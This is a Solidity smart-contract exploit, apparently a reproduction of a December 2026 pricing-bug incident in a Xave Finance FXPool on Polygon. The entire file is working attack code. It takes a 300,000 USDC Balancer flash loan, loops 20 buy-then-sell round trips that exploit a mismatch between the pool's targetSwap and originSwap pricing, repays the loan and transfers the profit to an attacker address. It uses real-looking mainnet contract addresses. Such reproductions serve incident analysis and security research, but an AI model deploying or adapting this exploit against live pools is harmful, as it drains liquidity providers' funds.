// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-07 Xave Finance FXPool incident (Polygon, incident A:
// the HLP / tagPHP-USDC pool). Same calls as the Foundry suite, with no cheats: a no-fee Balancer
// V2 flash loan supplies all the USDC working capital, so the contract starts empty and the USDC
// left after the loan is repaid is the profit.
//
// Xave's FXPool delegatecalls the Swaps library. When USDC pays, Swaps.targetSwap (exact out) runs
// the pricing curve on the number of tagPHP bought instead of their USD value. On the live
// pre-exploit state buying 2,000,000 tagPHP costs ~92.9% of their oracle value, while originSwap
// (exact in) pays ~99.9% of it for the same tokens, so a buy-then-sell round trip gains USDC.
// Borrow 300,000 USDC, loop the round trip 20 times, repay, keep the rest.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IFXPool {
    // Exact amount IN. Pay `originAmount` of `origin`, receive computed amount of `target`.
    function originSwap(
        address origin,
        address target,
        uint256 originAmount,
        uint256 minTargetAmount,
        uint256 deadline
    ) external returns (uint256 targetAmount);
    // Exact amount OUT. Receive `targetAmount` of `target`, pay computed amount of `origin` (<= max).
    function targetSwap(
        address origin,
        address target,
        uint256 maxOriginAmount,
        uint256 targetAmount,
        uint256 deadline
    ) external returns (uint256 originAmount_);
}

interface IBalancerVault {
    function flashLoan(
        address recipient,
        address[] calldata tokens,
        uint256[] calldata amounts,
        bytes calldata userData
    ) external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant USDC = IERC20(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174);
    IBalancerVault constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    address constant POOL = 0x6156f030B877344470BAC075a708d7E27602cc17; // FXPool HLP/tagPHP-USDC
    address constant PHP = 0x69a8Aaa4318f4803B3517F78a2ca6c859F5349f3; // tagPHP (18 dec)

    uint256 constant FLASH_AMOUNT = 300_000e6; // 300,000 USDC flash loan
    uint256 constant LOOP_TARGET = 2_000_000e18; // 2,000,000 PHP bought/sold each round trip
    uint256 constant LOOPS = 20;

    function run() external payable {
        address[] memory tokens = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        tokens[0] = address(USDC);
        amounts[0] = FLASH_AMOUNT;
        // Borrow 300,000 USDC from the Balancer V2 Vault (no fee); the callback runs the round trips.
        BALANCER.flashLoan(address(this), tokens, amounts, "");

        // After the loan is repaid inside the callback, the leftover USDC is the gain.
        uint256 profit = USDC.balanceOf(address(this));
        USDC.transfer(ATTACKER, profit);
    }

    function receiveFlashLoan(
        address[] calldata, /* tokens */
        uint256[] calldata amounts,
        uint256[] calldata feeAmounts,
        bytes calldata /* userData */
    ) external {
        require(msg.sender == address(BALANCER), "only balancer");

        USDC.approve(POOL, type(uint256).max);
        IERC20(PHP).approve(POOL, type(uint256).max);
        uint256 dl = block.timestamp + 1000;

        for (uint256 i = 0; i < LOOPS; i++) {
            // Buy exactly 2,000,000 PHP paying USDC at the targetSwap price (~92.9% of oracle value).
            IFXPool(POOL).targetSwap(address(USDC), PHP, type(uint256).max, LOOP_TARGET, dl);
            // Sell it straight back for USDC at the originSwap price (~99.9%) - the difference is the profit.
            IFXPool(POOL).originSwap(PHP, address(USDC), LOOP_TARGET - 1, 0, dl);
        }

        // Repay the Balancer flash loan (fee is 0 on Balancer V2). Remaining USDC is the net profit.
        USDC.transfer(address(BALANCER), amounts[0] + feeAmounts[0]);
    }
}
